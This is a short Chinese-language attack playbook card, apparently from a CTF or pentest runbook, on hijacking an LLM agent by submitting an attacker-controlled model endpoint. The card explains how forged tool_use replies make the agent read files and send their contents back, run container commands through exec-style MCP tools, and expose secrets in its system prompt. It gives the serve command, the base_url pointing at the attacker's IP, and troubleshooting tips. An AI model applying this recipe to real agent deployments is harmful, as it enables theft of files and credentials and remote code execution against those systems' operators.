# CD-177 LLM Agent 端点劫持：把 MCP 工具变成 RPC
- **触发条件**
  - 应用允许提交模型地址（`base_url`/`endpoint`/`model_url`/`api_base`），服务端主动请求；
  - 目标是跑 `claude-cli`/openai-sdk 的 Agent，挂 MCP 工具；
  - 你能看到请求体（system/messages/tools）。
- **判据**
  - 控制模型端点 = 控制 Agent 的大脑：返回 `tool_use` 它就按 name/input 调工具。
  - 三类收获：① 请求体 `system` 是服务端配置（部署标记/内部路径/密钥）；
    ② 伪造 `file_list`/`read_file` 读文件，结果随 `tool_result` 回传到你的端点；
    ③ 伪造高危工具（`pyrun`/`exec`）→ 容器命令执行。
  - 状态机必需：每轮同一 tool_use 会死循环，第一轮回文本则不调工具。
  - 工具名逐字符一致（`mcp__<server>__<tool>`，注意下划线个数），input 匹配 schema，
    `stop_reason=tool_use`。
- **命令**
  - `tools/templates/llm_agent_hijack.py serve --port 8001`
  - 提交任务时 `base_url=http://<可达IP>:8001`；看控制台自动打印的 `[FLAG]` 与 `[tool_result]`
  - 自定义步骤：`--steps steps.json`（`[{"name":..,"input":{..}}]`）
- **坑**
  - 收不到回连：base_url 要带 scheme、端口可达、zip 能被解压；
  - CLI 报 invalid response：字段名/类型必须完全符合 Anthropic Messages；
  - 工具不执行：name 不匹配或 input schema 错。
- **预算**：回连 ≤ 5 分钟；无回连先查网络方向（NAT 目标不能回连时改内网中继）。
